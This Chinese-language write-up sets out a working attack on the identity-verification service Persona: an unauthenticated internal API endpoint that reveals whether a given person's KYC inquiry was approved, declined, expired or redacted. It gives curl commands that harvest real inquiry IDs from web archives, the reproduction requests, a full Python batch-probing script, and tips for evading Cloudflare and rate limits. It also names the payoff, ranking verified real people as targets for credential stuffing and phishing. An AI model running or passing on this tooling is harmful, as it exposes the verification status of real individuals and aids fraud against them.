# Persona (withpersona.com) KYC 状态 oracle —— 未鉴权 inquiry-sessions

## 结论

`POST /api/internal/verify/v1/inquiry-sessions` 无需任何凭证，按 `meta.inquiryId`
回显该 inquiry 的真实状态，构成**匿名状态 oracle**：

| 响应 | details | 含义 |
|---|---|---|
| 404 len=41 | `{"errors":[{"title":"Record not found"}]}` | inquiryId 不存在（假 id 阴性对照） |
| 409 | `Cannot create session for inquiry with status approved` | 真实 id，持有人 KYC **已通过** |
| 409 | `Cannot create session for inquiry with status declined` | 真实 id，KYC **已拒绝** |
| 409 | `Cannot create session for inquiry with status expired` | 真实 id，会话**已过期** |
| 409 | `Inquiry already redacted` | 真实 id，数据**已抹除** |
| 2xx | 返回 inquiry-session 对象 | 真实 id 且仍为 `created` 态 |
| 400 | 参数/结构错误 | 请求体格式不对，未进入查询分支 |

要点：**只换 inquiryId 单变量**，details 随 id 真实状态变化 → 证明回显来自该 id 自身，
不是固定文案。

## 前置条件

- HTTPS 可达 `withpersona.com`，无需账号 / Cookie / Authorization / API key。
- 一个候选 `inquiryId`，形如 `inq_<30 位 base62>`。
- 请求头 `Persona-Device-Id` 可为任意自造 UUID（不校验归属）。
- 建议 ≥1.5s/请求。

## 候选 id 的被动获取

Persona 托管验证页的 URL 形如
`https://inquiry.withpersona.com/inquiry?inquiry-id=inq_XXXX`，
会被爬虫/归档收录，因此可以零接触目标用户地被动收集：

```bash
curl -s 'http://web.archive.org/cdx/search/cdx?url=inquiry.withpersona.com/inquiry*&fl=original&collapse=urlkey&output=json' \
 | grep -oE 'inq_[0-9A-Za-z]{27,32}' | sort -u > inquiry_ids.txt
```

（本轮即用此法收集到 997 个唯一真实 id，全部可被本 oracle 判定状态。）

## 最小复现

```bash
ID='inq_<30 位 base62>'
curl -sS -i --noproxy '*' -X POST \
  'https://withpersona.com/api/internal/verify/v1/inquiry-sessions' \
  -H 'Content-Type: application/json' \
  -H 'Persona-Device-Id: 5f0f5a3c-1111-4222-8333-444455556666' \
  --data "{\"data\":{\"type\":\"inquiry-session\"},\"meta\":{\"inquiryId\":\"$ID\"}}"
```

阴性对照（务必先做）：

```bash
curl -sS -i --noproxy '*' -X POST \
  'https://withpersona.com/api/internal/verify/v1/inquiry-sessions' \
  -H 'Content-Type: application/json' \
  -H 'Persona-Device-Id: 5f0f5a3c-1111-4222-8333-444455556666' \
  --data '{"data":{"type":"inquiry-session"},"meta":{"inquiryId":"inq_zzzzzzzzzzzzzzzzzzzzzzzzzzzzzz"}}'
# 期望 404 {"errors":[{"title":"Record not found"}]}
# 若假 id 也返回 409/200，说明打到的是统一拦截层，结论作废
```

## 读面（对照用，不可用于取 attributes）

```bash
curl -sS -i --noproxy '*' \
  "https://withpersona.com/api/internal/verify/v1/inquiries/$ID" \
  -H 'Accept: application/vnd.api+json' \
  -H 'Persona-Version: 2025-11-18'
```

- `status=created` 的 inquiry → `200`，返回完整 inquiry JSON（实测 44212 字节，含 attributes）。
- 终态（approved/declined/expired/redacted）→ `409 len=99`
  `{"errors":[{"title":"Conflict","details":"Inquiry cannot be fetched without being authenticated"}]}`
  即终态读面被封，**oracle 只泄漏状态位，不含 PII 字段**。

## 批量脚本（按上述实测请求形状复刻）

```python
#!/usr/bin/env python3
# persona_inquiry_status_oracle.py
# 用法: python persona_inquiry_status_oracle.py inquiry_ids.txt [--delay 1.6]
import json, re, sys, time, uuid
import requests

URL = "https://withpersona.com/api/internal/verify/v1/inquiry-sessions"
HDR = {
    "Content-Type": "application/json",
    "Persona-Device-Id": str(uuid.uuid4()),
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
}
PATTERNS = [
    (r"Record not found", "not_found"),
    (r"status approved", "approved"),
    (r"status declined", "declined"),
    (r"status expired", "expired"),
    (r"already redacted", "redacted"),
    (r"Cannot create session for inquiry with status (\w+)", None),
]

def classify(code, text):
    if code == 404:
        return "not_found"
    for pat, label in PATTERNS:
        m = re.search(pat, text)
        if m:
            return label or ("status:" + m.group(1))
    if 200 <= code < 300:
        return "created(可建 session)"
    return f"other:{code}"

def probe(inq, s):
    body = {"data": {"type": "inquiry-session"}, "meta": {"inquiryId": inq}}
    try:
        r = s.post(URL, headers=HDR, json=body, timeout=20)
    except Exception as e:
        return "error", str(e)[:80]
    return classify(r.status_code, r.text), r.text[:200]

def main():
    path = sys.argv[1]
    delay = 1.6
    if "--delay" in sys.argv:
        delay = float(sys.argv[sys.argv.index("--delay") + 1])
    ids = [l.strip() for l in open(path) if l.strip()]
    s = requests.Session()
    s.trust_env = False  # 避免本机代理干扰
    # 先做阴性对照
    ctl, _ = probe("inq_" + "z" * 30, s)
    print(f"[control] fake id -> {ctl}")
    if ctl != "not_found":
        print("!! 对照不是 404，结论不可信，中止")
        return
    for i, inq in enumerate(ids, 1):
        verdict, raw = probe(inq, s)
        print(f"{i:4d} {inq} -> {verdict}  {raw[:120]!r}")
        if i < len(ids):
            time.sleep(delay)

if __name__ == "__main__":
    main()
```

## 判定成立 / 不成立

- **成立**：同一端点、同一请求体，只改 `meta.inquiryId`，details 随 id 变化；且假 id 稳定 404。
- **不成立**：假 id 也 409/200（统一拦截层）；所有 id 返回同一文案（id 未进查询分支）；
  返回 HTML/挑战页（边缘防护，不是应用响应）。

## 影响与边界

- 泄漏的是**状态位**：`id 存在性 + KYC approved/declined/expired/redacted`。
- 不直接回显姓名 / 手机号 / 证件字段（终态 GET 被 409 挡）。
- 实际价值：把「一堆泄漏的 inquiryId」变成「哪些真实个人已通过实名认证」的名单，
  可作为撞库/社工/定向钓鱼的优先级排序信号；也用于确认某 id 是否有效。

## 失败常见原因排查

| 现象 | 原因 |
|---|---|
| 403 / Cloudflare 挑战页 | 需浏览器 UA；必要时换 curl_cffi `impersonate="chrome124"` |
| 返回 HTML | 路径写成公开的 `/api/v1/...`；正确是 `/api/internal/verify/v1/...` |
| 400 | `Content-Type` 不是 `application/json`，或 body 不是 `{"data":{"type":"inquiry-session"},"meta":{"inquiryId":...}}` |
| 429 | 降速到 ≥1.6s/请求（本环境实测该速率零 429） |
| 全部同文案 | 未真正查询该 id；核对 inquiryId 是否含前缀 `inq_`、长度是否正确 |